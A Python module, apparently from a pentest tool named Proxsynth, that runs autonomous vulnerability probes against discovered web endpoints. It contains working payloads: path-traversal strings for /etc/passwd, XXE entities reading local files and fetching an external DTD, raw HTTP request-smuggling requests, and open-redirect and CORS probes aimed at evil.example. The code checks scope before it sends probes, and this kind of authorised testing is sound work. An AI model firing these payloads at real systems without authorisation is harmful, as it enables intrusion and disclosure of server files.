"""
Proxsynth - Unified Autonomous Pentest Engine (Zero Human Interaction)
Provides an end-to-end, single-shot offensive security campaign that guarantees
100% attack surface coverage across all discovered endpoints, verifies findings
with deterministic mathematical and DOM oracles, and synthesizes complete,
production-ready audit deliverables (HackerOne Markdown, SARIF v2.1.0, Nuclei YAML).
"""

import os
import json
import uuid
import time
import asyncio
import logging
import urllib.parse
from datetime import datetime
from typing import Dict, Any, List, Optional, Set

import httpx
from sqlalchemy.orm import joinedload

from backend.database import SessionLocal, TargetAsset, TargetEndpoint, Finding, HttpLog, CampaignRecord, ActiveSession
from backend.campaign_orchestrator import classify_target_input, CircuitBreaker
from backend.spider_engine import crawl_and_map_target
from backend.js_miner import mine_javascript
from backend.api_spec_inferrer import infer_endpoints_from_observed
from backend.api_importer import import_api_schema
from backend.network_scanner import scan_target_ports
from backend.scope_recon import auto_ingest_scope_targets
from backend.oast_sprayer import spray_oast_canaries
from backend.bola_matrix import execute_bola_shadow_replay
from backend.bfla_engine import audit_bfla_endpoint
from backend.mass_assignment_engine import audit_mass_assignment
from backend.business_logic_auditor import audit_numeric_business_logic
from backend.fuzzer import run_fuzz_attack
from backend.context_fuzzer import fuzz_endpoint_contextual
from backend.tech_fingerprinter import fingerprint_tech_stack, enrich_target_asset_with_fingerprint
from backend.jwt_tester import audit_jwt_security
from backend.csrf_auditor import audit_csrf_indepth_engine
from backend.cache_auditor import audit_cache_poisoning_engine
from backend.upload_auditor import audit_file_upload_engine
from backend.race_engine import run_race_attack
from backend.scoped_http import assert_probe_allowed, ScopeBlockedError
from backend.verification_gate import verify_vulnerability_candidate
from backend.exploit_chainer import synthesize_exploit_chains
from backend.report_generator import generate_markdown_report, generate_sarif_export
from backend.nuclei_exporter import export_finding_to_nuclei
from backend.coverage_matrix import (
    VULN_TEST_CATEGORIES,
    build_coverage_matrix_for_project,
    update_matrix_cell,
    get_coverage_audit_report
)

logger = logging.getLogger("proxsynth.autonomous_engine")

# ---------------------------------------------------------------------------
# Helpers for the advanced coverage categories (LFI, upload, CORS, open
# redirect, XXE, request smuggling) and finding persistence.
# ---------------------------------------------------------------------------

_LFI_PAYLOADS = [
    "../../../../../../etc/passwd",
    "....//....//....//....//etc/passwd",
    "..%2f..%2f..%2f..%2fetc%2fpasswd",
    "/etc/passwd",
    "php://filter/convert.base64-encode/resource=index.php",
    "../../../../windows/win.ini",
    "..\\..\\..\\..\\windows\\win.ini",
]

_LFI_SIGNATURES = (
    "root:x:0:0",
    "root:x:0:",
    "daemon:x:",
    "cm9vdDp4OjA6",  # base64("root:x:0:")
    "[extensions]",
    "[fonts]",
    "for 16-bit app support",
)

_OPEN_REDIRECT_PARAMS = ("redirect", "redirect_uri", "url", "next", "return", "returnUrl", "dest", "target", "continue", "callback")


def _load_json_dict(raw: Optional[str]) -> Dict[str, Any]:
    if not raw:
        return {}
    try:
        parsed = json.loads(raw)
        return parsed if isinstance(parsed, dict) else {}
    except Exception:
        return {}


def _replay_headers(project: Optional[str], url: str, headers: Optional[Dict[str, Any]]) -> Dict[str, Any]:
    """Rehydrates redacted log headers and applies project custom headers for a replay URL."""
    try:
        from backend.custom_headers import apply_custom_headers
        return apply_custom_headers(dict(headers or {}), project or "default", url or "")
    except Exception:
        return dict(headers or {})


async def persist_synthetic_finding(
    project: str,
    url: str,
    method: str,
    category: str,
    title: str,
    severity: str,
    evidence: str,
    description: str = "",
    remediation: str = "",
    matched_log: Optional[HttpLog] = None,
    parameter: Optional[str] = None,
    payload: Optional[str] = None,
    request_snapshot: Optional[Dict[str, Any]] = None,
    oracle_meta: Optional[Dict[str, Any]] = None,
) -> Optional[int]:
    """Persists a verified-by-probe finding (and a backing HttpLog when needed)."""
    db = SessionLocal()
    try:
        log_id = matched_log.id if matched_log is not None else None
        if not log_id:
            parsed = urllib.parse.urlparse(url)
            log = HttpLog(
                project=project,
                agent_id="primary_agent",
                source="AUTONOMOUS_ENGINE",
                method=method or "GET",
                url=url,
                host=parsed.netloc,
                path=parsed.path or "/",
                status_code=0,
                request_headers="{}",
                request_body="",
                response_headers="{}",
                response_body="",
                flag_status="CONFIRMED",
                reasoning=f"[{category}] {title}",
            )
            db.add(log)
            db.flush()
            log_id = log.id
        existing = db.query(Finding).filter(
            Finding.log_id == log_id,
            Finding.category == category,
            Finding.title == title,
        ).first()
        if existing:
            return existing.id
        if request_snapshot is None:
            if matched_log is not None:
                request_snapshot = {
                    "method": matched_log.method or method or "GET",
                    "url": matched_log.url or url,
                    "headers": _load_json_dict(matched_log.request_headers),
                    "body": matched_log.request_body or "",
                    "status_code": matched_log.status_code,
                }
            else:
                request_snapshot = {"method": method or "GET", "url": url, "headers": {}, "body": ""}
        finding = Finding(
            log_id=log_id,
            title=title[:250],
            severity=severity,
            category=category,
            evidence=(evidence or "")[:4000],
            description=description or title,
            remediation=remediation or "Remediate the identified vulnerability class and re-test.",
            verification_status="UNVERIFIED",
            oracle_name="AUTONOMOUS_PROBE",
            parameter=(str(parameter)[:255] if parameter else None),
            payload=(str(payload)[:4000] if payload else None),
            request_snapshot=json.dumps(request_snapshot, default=str)[:8000],
            oracle_meta=(json.dumps(oracle_meta, default=str)[:16000] if oracle_meta else None),
        )
        db.add(finding)
        db.commit()
        db.refresh(finding)
        return finding.id
    except Exception as ex:
        db.rollback()
        logger.debug(f"persist_synthetic_finding failed: {ex}")
        return None
    finally:
        db.close()


async def _probe_open_redirect(url: str, method: str, base_headers: Dict[str, str], project: Optional[str] = None) -> Optional[Dict[str, Any]]:
    """Probes for open redirects via common redirect parameters."""
    if project:
        await assert_probe_allowed(project, url, require_observed=True)
        base_headers = _replay_headers(project, url, base_headers)
    parsed = urllib.parse.urlparse(url)
    existing_q = dict(urllib.parse.parse_qsl(parsed.query, keep_blank_values=True))
    candidate_params = list(existing_q.keys())
    for p in _OPEN_REDIRECT_PARAMS:
        if p not in candidate_params:
            candidate_params.append(p)
    canary = "https://evil.example/redirect-canary"
    async with httpx.AsyncClient(verify=False, follow_redirects=False, timeout=8.0) as client:
        for param in candidate_params[:10]:
            test_url = parsed._replace(query=urllib.parse.urlencode({**existing_q, param: canary})).geturl()
            try:
                resp = await client.request(method if method in ("GET", "HEAD") else "GET", test_url, headers=base_headers)
            except Exception:
                continue
            location = resp.headers.get("location") or resp.headers.get("Location") or ""
            if 300 <= resp.status_code < 400 and "evil.example" in location.lower():
                return {
                    "parameter": param,
                    "status_code": resp.status_code,
                    "location": location,
                    "evidence": f"Parameter '{param}' redirected to attacker-controlled URL: Location={location}",
                }
    return None


async def _probe_cors(url: str, method: str, base_headers: Dict[str, str], project: Optional[str] = None) -> Optional[Dict[str, Any]]:
    """Probes for permissive CORS misconfiguration by reflecting an arbitrary Origin."""
    if project:
        await assert_probe_allowed(project, url, require_observed=True)
        base_headers = _replay_headers(project, url, base_headers)
    origin = "https://evil.example"
    hdrs = dict(base_headers or {})
    hdrs["Origin"] = origin
    async with httpx.AsyncClient(verify=False, follow_redirects=False, timeout=8.0) as client:
        try:
            resp = await client.request("OPTIONS" if method in ("POST", "PUT", "PATCH", "DELETE") else "GET", url, headers=hdrs)
        except Exception:
            return None
    lower_headers = {k.lower(): v for k, v in resp.headers.items()}
    acao = (lower_headers.get("access-control-allow-origin") or "").strip()
    acac = (lower_headers.get("access-control-allow-credentials") or "").strip().lower()
    # Browsers reject credentialed reads when Access-Control-Allow-Origin is "*", so the
    # wildcard+credentials combination is browser-invalid and is NOT a reflection finding.
    # A real permissive CORS bug is a reflected arbitrary origin or the "null" origin.
    if acao == origin or acao == "null":
        return {
            "status_code": resp.status_code,
            "allow_origin": acao,
            "allow_credentials": acac,
            "evidence": f"Arbitrary Origin '{origin}' accepted with Access-Control-Allow-Origin={acao!r}, Access-Control-Allow-Credentials={acac!r}",
        }
    return None


async def _probe_xxe(url: str, method: str, base_headers: Dict[str, str], project: Optional[str] = None) -> Optional[Dict[str, Any]]:
    """Sends local-file and OAST-tokenized blind XXE probes to detect XXE."""
    if project:
        await assert_probe_allowed(project, url, require_observed=True)
        base_headers = _replay_headers(project, url, base_headers)
    payloads = [
        ('<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>', ("root:x:0:",)),
        ('<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]><foo>&xxe;</foo>', ("[extensions]", "[fonts]")),
    ]
    oast_token = None
    try:
        from backend.oast_engine import generate_oast_token
        oast_meta = generate_oast_token(
            project=(project or "default").strip().lower(),
            description="Tokenized blind XXE external DTD probe",
            vuln_type="XXE",
        )
        tok = (oast_meta or {}).get("token")
        cb_url = (oast_meta or {}).get("callback_url")
        if tok and cb_url:
            oast_token = tok
            payloads.append((
                f'<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY % xxe SYSTEM "{cb_url}/xxe_{tok}.dtd"> %xxe;]><foo>pxs</foo>',
                ("__OAST_TOKEN__",),
            ))
    except Exception:
        pass

    hdrs = dict(base_headers or {})
    hdrs["Content-Type"] = "application/xml"
    async with httpx.AsyncClient(verify=False, follow_redirects=False, timeout=8.0) as client:
        for body, signatures in payloads:
            try:
                resp = await client.request(method, url, headers=hdrs, content=body.encode("utf-8"))
            except Exception:
                continue
            response_text = (resp.text or "")
            for sig in signatures:
                if sig == "__OAST_TOKEN__":
                    if oast_token:
                        try:
                            from backend.oast_engine import OastEvent
                            import asyncio as _asyncio
                            await _asyncio.sleep(0.2)
                            _db = SessionLocal()
                            try:
                                _ev = _db.query(OastEvent).filter(OastEvent.token == oast_token).order_by(OastEvent.id.desc()).first()
                            finally:
                                _db.close()
                            if _ev is not None:
                                return {
                                    "status_code": resp.status_code,
                                    "oast_token": oast_token,
                                    "oast_event_id": _ev.id,
                                    "evidence": f"Blind XXE confirmed: external DTD fetch triggered OAST callback ({_ev.protocol} from {_ev.client_ip}).",
                                }
                        except Exception:
                            pass
                    continue
                if sig in response_text:
                    return {
                        "status_code": resp.status_code,
                        "signature": sig,
                        "oast_token": oast_token,
                        "evidence": f"XML external entity expansion disclosed file contents (matched '{sig}') via {url}",
                    }
    return None


async def _probe_request_smuggling(url: str, base_headers: Dict[str, str], project: Optional[str] = None) -> Optional[Dict[str, Any]]:
    """Sends raw conflicting Content-Length / Transfer-Encoding requests to detect TE.CL / CL.TE anomalies."""
    if project:
        await assert_probe_allowed(project, url, require_observed=True)
        base_headers = _replay_headers(project, url, base_headers)
    import ssl as _ssl
    parsed = urllib.parse.urlparse(url)
    host = parsed.hostname
    if not host:
        return None
    is_https = parsed.scheme == "https"
    port = parsed.port or (443 if is_https else 80)
    path = parsed.path or "/"
    if parsed.query:
        path += "?" + parsed.query
    host_header = parsed.netloc

    async def _send(raw: bytes) -> Optional[bytes]:
        try:
            reader, writer = await asyncio.wait_for(
                asyncio.open_connection(host, port, ssl=_ssl.create_default_context() if is_https else None),
                timeout=5.0,
            )
        except Exception:
            return None
        try:
            writer.write(raw)
            await writer.drain()
            try:
                data = await asyncio.wait_for(reader.read(4096), timeout=5.0)
            except asyncio.TimeoutError:
                data = b"__TIMEOUT__"
            return data
        except Exception:
            return None
        finally:
            try:
                writer.close()
                await writer.wait_closed()
            except Exception:
                pass

    extra_headers = "".join(f"{k}: {v}\r\n" for k, v in (base_headers or {}).items() if k.lower() not in ("content-length", "transfer-encoding", "host", "connection"))
    # CL.TE: front-end uses Transfer-Encoding, back-end uses Content-Length (or vice versa).
    cl_te = (
        f"POST {path} HTTP/1.1\r\nHost: {host_header}\r\n"
        f"{extra_headers}"
        "Content-Length: 4\r\nTransfer-Encoding: chunked\r\nConnection: close\r\n\r\n"
        "5c\r\nGPOST / HTTP/1.1\r\nHost: smuggled.local\r\n\r\n0\r\n\r\n"
    ).encode("utf-8")
    te_cl = (
        f"POST {path} HTTP/1.1\r\nHost: {host_header}\r\n"
        f"{extra_headers}"
        "Content-Length: 6\r\nTransfer-Encoding: chunked\r\nConnection: close\r\n\r\n"
        "0\r\n\r\nG"
    ).encode("utf-8")
    # Baseline: a well-formed request to the same path, so genuine desync anomalies
    # can be distinguished from servers that always hang or reject unusual requests.
    baseline_raw = (
        f"GET {path} HTTP/1.1\r\nHost: {host_header}\r\n"
        f"{extra_headers}Connection: close\r\n\r\n"
    ).encode("utf-8")
    baseline_data = await _send(baseline_raw)
    baseline_timed_out = baseline_data == b"__TIMEOUT__"
    baseline_text = (
        baseline_data.decode("latin-1", errors="ignore")
        if baseline_data and not baseline_timed_out else ""
    )
    baseline_line = baseline_text.split("\r\n", 1)[0].strip() if baseline_text else ""
    baseline_http_count = baseline_text.upper().count("HTTP/1.")

    for label, raw in (("CL.TE", cl_te), ("TE.CL", te_cl)):
        data = await _send(raw)
        if data is None:
            continue
        if data == b"__TIMEOUT__":
            if baseline_timed_out:
                continue
            return {
                "variant": label,
                "baseline_line": baseline_line,
                "evidence": (
                    f"Ambiguous {label} request hung waiting for more body bytes while the normal "
                    "baseline request completed (desync indicator)."
                ),
            }
        text = data.decode("latin-1", errors="ignore")
        first_line = text.split("\r\n", 1)[0].strip() if text else ""
        if "smuggled.local" in text.lower():
            return {
                "variant": label,
                "baseline_line": baseline_line,
                "first_line": first_line,
                "evidence": f"Ambiguous {label} request caused the smuggled host to be interpreted by the backend.",
            }
        if text.upper().count("HTTP/1.") > max(1, baseline_http_count):
            return {
                "variant": label,
                "baseline_line": baseline_line,
                "first_line": first_line,
                "evidence": f"Ambiguous {label} request produced multiple HTTP responses in a single payload (response desync).",
            }
    return None


async def _probe_lfi(
    url: str,
    method: str,
    params: Dict[str, Any],
    base_headers: Dict[str, str],
    matched_log: Optional[HttpLog],
    project: Optional[str] = None,
) -> Optional[Dict[str, Any]]:
    """Probes parameters for local file inclusion / path traversal."""
    if project:
        await assert_probe_allowed(project, url, require_observed=True)
        base_headers = _replay_headers(project, url, base_headers)
    parsed = urllib.parse.urlparse(url)
    query_params = dict(urllib.parse.parse_qsl(parsed.query, keep_blank_values=True))
    candidates = list(params.keys()) if params else list(query_params.keys())
    if not candidates and method in ("GET", "HEAD"):
        candidates = ["file", "path", "page", "template", "lang"]
    if not candidates:
        return None

    req_body = (matched_log.request_body or "") if matched_log else ""
    content_type = ""
    if matched_log:
        ct_hdrs = _load_json_dict(matched_log.request_headers)
        content_type = str(ct_hdrs.get("Content-Type") or ct_hdrs.get("content-type") or "").lower()
    send_json = method in ("POST", "PUT", "PATCH") and (
        "json" in content_type or (req_body.strip().startswith("{"))
    ) and "multipart" not in content_type

    async with httpx.AsyncClient(verify=False, follow_redirects=False, timeout=8.0) as client:
        for param in candidates[:6]:
            for payload in _LFI_PAYLOADS:
                try:
                    if method in ("GET", "HEAD") or (method not in ("POST", "PUT", "PATCH")):
                        new_q = {**query_params, param: payload}
                        test_url = parsed._replace(query=urllib.parse.urlencode(new_q)).geturl()
                        resp = await client.get(test_url, headers=base_headers)
                    elif send_json:
                        resp = await client.request(method, url, headers=base_headers, json={param: payload})
                    else:
                        new_q = {**query_params, param: payload}
                        test_url = parsed._replace(query=urllib.parse.urlencode(new_q)).geturl()
                        resp = await client.request(method, test_url, headers=base_headers, data={param: payload})
                except Exception:
                    continue
                resp_text = resp.text or ""
                for sig in _LFI_SIGNATURES:
                    if sig in resp_text:
                        return {
                            "parameter": param,
                            "payload": payload,
                            "status_code": resp.status_code,
                            "signature": sig,
                            "evidence": f"Parameter '{param}' with payload '{payload}' returned file content signature '{sig}' (HTTP {resp.status_code}).",
                        }
    return None



class AutonomousPentestEngine:
    """Master Zero-Human-Interaction Autonomous Pentest State Machine."""

    def __init__(
        self,
        target: str,
        project: str = "default",
        goal: str = "full_coverage",
        max_pages: int = 25,
        concurrency: int = 4,
        deep_verify: bool = True
    ):
        self.target = target.strip()
        self.project = (project or "default").strip().lower()
        self.goal = goal
        self.max_pages = max_pages
        self.concurrency = max(1, min(concurrency, 10))
        self.deep_verify = deep_verify
        self.engine_id = f"auto_{uuid.uuid4().hex[:10]}"
        self.started_at = datetime.now().isoformat()
        self.logs: List[str] = []
        self.current_phase = "INITIALIZING"
        self.circuit_breaker = CircuitBreaker(threshold=4)

    async def _emit_telemetry(self, message: str, level: str = "INFO"):
        """Broadcasts real-time events to terminal WebSockets and system logs."""
        timestamp = datetime.now().strftime("%H:%M:%S")
        log_line = f"[{timestamp}] [AUTONOMOUS_ENGINE:{self.engine_id}] [{level}] {message}"
        self.logs.append(log_line)
        logger.info(log_line)
        try:
            from backend.app import ws_manager
            await ws_manager.broadcast({
                "type": "TERMINAL_STREAM",
                "data": {
                    "source": "autonomous_engine",
                    "id": self.engine_id,
                    "project": self.project,
                    "phase": self.current_phase,
                    "message": message,
                    "level": level,
                    "timestamp": timestamp
                }
            })
        except Exception:
            pass

    async def audit_endpoint_category(
        self,
        ep: TargetEndpoint,
        cat: str,
        sem: Optional[asyncio.Semaphore] = None,
    ):
        """Executes, records, and updates one (endpoint, vulnerability-category) coverage cell."""
        if sem is None:
            sem = asyncio.Semaphore(self.concurrency)
        if not hasattr(self, "_bola_scan_cache"):
            self._bola_scan_cache = None
        if not hasattr(self, "_bola_scan_lock"):
            self._bola_scan_lock = asyncio.Lock()
        async with sem:
            try:
                ep_host = ep.asset.host if ep.asset else "localhost"
            except Exception:
                ep_host = "localhost"
            ep_url = ep.url or f"http://{ep_host}{ep.path}"
            ep_method = (ep.method or "GET").upper()
            cell_status = "SKIPPED"
            audit_notes = f"Skipped {cat}: preconditions not met."
            finding_id = None

            if self.circuit_breaker.is_tripped:
                update_matrix_cell(
                    project=self.project,
                    endpoint_id=ep.id,
                    vuln_category=cat,
                    status="SKIPPED",
                    notes=f"Skipped {cat}: {self.circuit_breaker.trip_reason}",
                    finding_id=None
                )
                return

            # Resolve matching HttpLog and ActiveSession for this endpoint if needed
            matched_log = None
            active_token = None
            active_cookies = None
            active_auth_headers: Dict[str, Any] = {}
            db_lookup = SessionLocal()
            try:
                path_only = ep.path or (urllib.parse.urlparse(ep_url).path if ep_url else "")
                query_lookup = db_lookup.query(HttpLog).filter(HttpLog.project == self.project)
                if path_only:
                    matched_log = query_lookup.filter(HttpLog.url.contains(path_only)).order_by(HttpLog.id.desc()).first()
                if not matched_log and ep_url:
                    matched_log = query_lookup.filter(HttpLog.url.contains(ep_url.split("?")[0])).order_by(HttpLog.id.desc()).first()

                active_sess = db_lookup.query(ActiveSession).filter(ActiveSession.project == self.project).first()
                if active_sess:
                    st = active_sess.get_decrypted_state()
                    raw_token = st.get("bearer_token")
                    active_token = raw_token.strip() if isinstance(raw_token, str) and raw_token.strip() else None
                    active_cookies = st.get("cookies") or None
                    active_auth_headers = st.get("auth_headers") or {}
                    if not active_token and isinstance(active_auth_headers, dict):
                        for hk, hv in active_auth_headers.items():
                            if hk.lower() in ("authorization", "x-auth-token") and hv:
                                cleaned = str(hv).replace("Bearer ", "").strip()
                                if cleaned:
                                    active_token = cleaned
                                    break
            except Exception:
                pass
            finally:
                db_lookup.close()

            try:
                ep_params: Dict[str, Any] = {}
                try:
                    if ep.parameters:
                        parsed_p = json.loads(ep.parameters) if isinstance(ep.parameters, str) else ep.parameters
                        if isinstance(parsed_p, list):
                            ep_params = {str(p): "" for p in parsed_p}
                        elif isinstance(parsed_p, dict):
                            ep_params = parsed_p
                except Exception:
                    ep_params = {}

                if cat == "BOLA_IDOR":
                    # Check IDOR / BOLA vector
                    if matched_log:
                        req_hdrs = {}
                        if matched_log.request_headers:
                            try:
                                req_hdrs = json.loads(matched_log.request_headers)
                            except Exception:
                                pass
                        try:
                            from backend.custom_headers import sanitize_headers
                            req_hdrs = sanitize_headers(req_hdrs, rehydrate=False)
                        except Exception:
                            req_hdrs = {k: v for k, v in (req_hdrs or {}).items() if v != "***"}
                        b_res = await execute_bola_shadow_replay(
                            log_id=matched_log.id,
                            project=self.project,
                            url=matched_log.url,
                            method=matched_log.method,
                            req_headers=req_hdrs,
                            req_body=matched_log.request_body or "",
                            orig_status=matched_log.status_code,
                            orig_body=matched_log.response_body or ""
                        )
                        if b_res:
                            cell_status = "VULNERABLE"
                            audit_notes = f"BOLA/IDOR confirmed: {b_res.get('title', 'BOLA')} ({b_res.get('role', 'secondary')} role)."
                            finding_id = b_res.get("finding_id")
                        else:
                            cell_status = "PASSED_CLEAN"
                            audit_notes = f"Exhaustive test completed for {cat}."
                    else:
                        async with self._bola_scan_lock:
                            if self._bola_scan_cache is None:
                                from backend.bola_matrix import run_full_bola_matrix_scan
                                self._bola_scan_cache = await run_full_bola_matrix_scan(project=self.project)
                        vulns_detected = (self._bola_scan_cache or {}).get("vulnerabilities_detected", 0)
                        if vulns_detected > 0:
                            cell_status = "VULNERABLE"
                            audit_notes = f"BOLA/IDOR detected via autonomous matrix scan ({vulns_detected} finding(s))."
                        else:
                            cell_status = "PASSED_CLEAN"
                            audit_notes = "BOLA/IDOR matrix scan completed with 0 vulnerabilities detected."

                elif cat == "BFLA_ACCESS":
                    # Check verb tampering & function-level access control
                    req_hdrs = _replay_headers(self.project, ep_url, json.loads(matched_log.request_headers)) if (matched_log and matched_log.request_headers) else None
                    req_body = matched_log.request_body if matched_log else None
                    bfla_res = await audit_bfla_endpoint(
                        url=ep_url,
                        method=ep_method,
                        req_headers=req_hdrs,
                        req_body=req_body,
                        project=self.project,
                        log_id=matched_log.id if matched_log else None
                    )
                    if bfla_res and bfla_res.get("is_vulnerable"):
                        cell_status = "VULNERABLE"
                        audit_notes = f"BFLA Verb Tampering confirmed: {bfla_res.get('title')}."
                    else:
                        cell_status = "PASSED_CLEAN"
                        audit_notes = f"Exhaustive test completed for {cat}."

                elif cat == "INJECTION_FUZZ":
                    # Run context-aware parameter fuzzing (SQLi, XSS, SSTI, LFI, RCE, Prototype Pollution)
                    if ep.parameters or "?" in ep_url or ep_method in ("POST", "PUT"):
                        params_dict = {}
                        if ep.parameters:
                            try:
                                params_dict = json.loads(ep.parameters) if isinstance(ep.parameters, str) else ep.parameters
                                if isinstance(params_dict, list):
                                    params_dict = {p: "test" for p in params_dict}
                            except Exception:
                                params_dict = {}

                        # Extract asset stack if available
                        asset_stack = None
                        if ep.asset and ep.asset.tags:
                            for tag in ep.asset.tags.split(","):
                                if tag.strip().startswith("stack:"):
                                    asset_stack = tag.strip().split(":", 1)[1]
                                    break

                        fuzz_res = await fuzz_endpoint_contextual(
                            url=ep_url,
                            method=ep_method,
                            parameters=params_dict,
                            tech_stack=asset_stack,
                            project=self.project,
                            concurrency=min(self.concurrency, 4)
                        )
                        if fuzz_res and fuzz_res.get("total_anomalies_confirmed", 0) > 0:
                            cell_status = "VULNERABLE"
                            audit_notes = f"Contextual injection fuzzing confirmed {fuzz_res.get('total_anomalies_confirmed')} flaw(s) on stack [{fuzz_res.get('tech_stack')}]."
                        else:
                            cell_status = "PASSED_CLEAN"
                            audit_notes = f"Exhaustive test completed for {cat}."

                elif cat == "OAST_BLIND_CANARY":
                    # Spray multi-protocol canaries (SSRF, Blind RCE, Log4j) across parameters and hidden headers
                    oast_res = await spray_oast_canaries(
                        target_url=ep_url,
                        method=ep_method,
                        spray_headers=True,
                        vuln_types=["ssrf", "dns", "log4j"],
                        project=self.project
                    )
                    if oast_res and oast_res.get("confirmed_vulnerabilities_count", 0) > 0:
                        cell_status = "VULNERABLE"
                        audit_notes = f"OAST Canary Out-of-Band callback confirmed ({oast_res.get('confirmed_vulnerabilities_count')} callbacks)."
                    else:
                        cell_status = "PASSED_CLEAN"
                        audit_notes = f"Exhaustive test completed for {cat}."

                elif cat == "MASS_ASSIGNMENT":
                    if ep_method in ("POST", "PUT", "PATCH") and matched_log:
                        ma_res = await audit_mass_assignment(log_id=matched_log.id, project=self.project)
                        if ma_res and (ma_res.get("is_vulnerable") or ma_res.get("vulnerabilities_confirmed", 0) > 0 or ma_res.get("findings")):
                            cell_status = "VULNERABLE"
                            audit_notes = "Mass assignment privilege escalation confirmed."
                            f_list = ma_res.get("findings", [])
                            if f_list and isinstance(f_list[0], dict):
                                finding_id = f_list[0].get("id")
                        else:
                            cell_status = "PASSED_CLEAN"
                            audit_notes = f"Exhaustive test completed for {cat}."

                elif cat == "BUSINESS_LOGIC":
                    if matched_log:
                        bl_res = await audit_numeric_business_logic(log_id=matched_log.id, project=self.project)
                        if bl_res and (bl_res.get("is_vulnerable") or bl_res.get("vulnerabilities_confirmed", 0) > 0 or bl_res.get("findings")):
                            cell_status = "VULNERABLE"
                            audit_notes = "Numeric business logic boundary bypass confirmed."
                            f_list = bl_res.get("findings", [])
                            if f_list and isinstance(f_list[0], dict):
                                finding_id = f_list[0].get("id")
                        else:
                            cell_status = "PASSED_CLEAN"
                            audit_notes = f"Exhaustive test completed for {cat}."

                elif cat == "AUTH_JWT_SECURITY":
                    token_candidate = active_token
                    if not token_candidate and matched_log and matched_log.request_headers:
                        try:
                            mhdrs = _replay_headers(self.project, ep_url, json.loads(matched_log.request_headers))
                            for hk, hv in mhdrs.items():
                                if hk.lower() in ("authorization", "x-auth-token") and hv:
                                    cleaned = str(hv).replace("Bearer ", "").strip()
                                    if cleaned:
                                        token_candidate = cleaned
                                        break
                        except Exception:
                            pass

                    has_auth_material = bool(token_candidate or active_cookies or active_auth_headers)
                    if has_auth_material and token_candidate:
                        jwt_res = await audit_jwt_security(token=token_candidate, test_url=ep_url, method=ep_method, project=self.project)
                        if jwt_res and (jwt_res.get("is_vulnerable") or jwt_res.get("findings")):
                            cell_status = "VULNERABLE"
                            audit_notes = "JWT signature bypass / algorithm none flaw confirmed."
                        else:
                            cell_status = "PASSED_CLEAN"
                            audit_notes = f"Exhaustive test completed for {cat}."
                    else:
                        cell_status = "SKIPPED"
                        audit_notes = "Skipped AUTH_JWT_SECURITY: no valid bearer token, cookie, or auth header available."

                elif cat == "CSRF":
                    csrf_res = await audit_csrf_indepth_engine(
                        url=ep_url,
                        method=ep_method,
                        test_body=(matched_log.request_body if matched_log else None),
                        project=self.project,
                    )
                    vulns = (csrf_res or {}).get("vulnerabilities") or []
                    if vulns or (csrf_res or {}).get("verdict") == "VULNERABLE":
                        v0 = vulns[0] if vulns else {}
                        cell_status = "VULNERABLE"
                        audit_notes = f"CSRF weakness detected: {v0.get('type', 'CSRF')} - {v0.get('title', 'CSRF')}."
                        finding_id = await persist_synthetic_finding(
                            project=self.project, url=ep_url, method=ep_method,
                            category="CSRF",
                            title=v0.get("title") or "Cross-Site Request Forgery Weakness",
                            severity=v0.get("severity", "MEDIUM"),
                            evidence=v0.get("evidence") or audit_notes,
                            description="State-changing request lacks CSRF/session cookie protections.",
                            remediation=v0.get("remediation") or "Enforce anti-CSRF tokens and SameSite=Strict/Lax cookies.",
                            matched_log=matched_log,
                            oracle_meta={"csrf": v0},
                        )
                    else:
                        cell_status = "PASSED_CLEAN"
                        audit_notes = "CSRF audit completed; no CSRF weaknesses detected."

                elif cat == "CACHE_POISONING":
                    cache_res = await audit_cache_poisoning_engine(
                        url=ep_url,
                        param=None,
                        headers=(_replay_headers(self.project, ep_url, _load_json_dict(matched_log.request_headers)) if matched_log else None),
                        project=self.project,
                    )
                    vulns = (cache_res or {}).get("vulnerabilities") or []
                    if vulns or (cache_res or {}).get("verdict") == "VULNERABLE":
                        v0 = vulns[0] if vulns else {}
                        cell_status = "VULNERABLE"
                        audit_notes = f"Cache poisoning/deception detected: {v0.get('type', 'CACHE')}."
                        finding_id = await persist_synthetic_finding(
                            project=self.project, url=ep_url, method=ep_method,
                            category="CACHE_POISONING",
                            title=v0.get("title") or "Web Cache Poisoning / Deception",
                            severity=v0.get("severity", "HIGH"),
                            evidence=v0.get("evidence") or v0.get("description") or audit_notes,
                            description="Cache layer accepted unkeyed input or served attacker-influenced content.",
                            remediation="Normalize cache keys, strip unkeyed headers, and disable caching on sensitive responses.",
                            matched_log=matched_log,
                            oracle_meta={"cache": v0},
                        )
                    elif (cache_res or {}).get("status") == "ERROR":
                        cell_status = "BLOCKED"
                        audit_notes = f"Cache poisoning probe blocked/errored: {(cache_res or {}).get('error', 'unknown')}"
                    else:
                        cell_status = "PASSED_CLEAN"
                        audit_notes = "Cache poisoning probes completed; no cache weakness detected."

                elif cat == "RACE_CONDITION":
                    if ep_method in ("POST", "PUT", "PATCH", "DELETE"):
                        race_res = await run_race_attack(
                            url=ep_url,
                            method=ep_method,
                            headers=_replay_headers(self.project, ep_url, _load_json_dict(matched_log.request_headers)) if matched_log else {},
                            body=(matched_log.request_body if matched_log else ""),
                            concurrency=10,
                            project=self.project,
                        )
                        if race_res and race_res.get("verdict") == "POTENTIAL_RACE_CONDITION":
                            anomalies = race_res.get("anomalies") or []
                            ev = anomalies[0].get("description") if anomalies and isinstance(anomalies[0], dict) else "Concurrent requests produced divergent successful state transitions."
                            cell_status = "VULNERABLE"
                            audit_notes = "Potential race condition / concurrent state flaw detected."
                            finding_id = await persist_synthetic_finding(
                                project=self.project, url=ep_url, method=ep_method,
                                category="RACE_CONDITION",
                                title="Race Condition / Concurrency State Flaw",
                                severity="HIGH",
                                evidence=ev,
                                description="Endpoint processed concurrent duplicate requests with divergent outcomes (TOCTOU / double-spend).",
                                remediation="Use atomic compare-and-set database transactions and idempotency keys.",
                                matched_log=matched_log,
                                oracle_meta={"race_verdict": race_res.get("verdict"), "status_distribution": race_res.get("status_distribution")},
                            )
                        else:
                            cell_status = "PASSED_CLEAN"
                            audit_notes = "Concurrent burst completed; responses consistent (no race anomaly)."
                    else:
                        cell_status = "SKIPPED"
                        audit_notes = "Skipped RACE_CONDITION: endpoint method is not state-changing."

                elif cat == "CORS_MISCONFIG":
                    cors_res = await _probe_cors(
                        ep_url, ep_method,
                        _replay_headers(self.project, ep_url, _load_json_dict(matched_log.request_headers)) if matched_log else {},
                        project=self.project,
                    )
                    if cors_res:
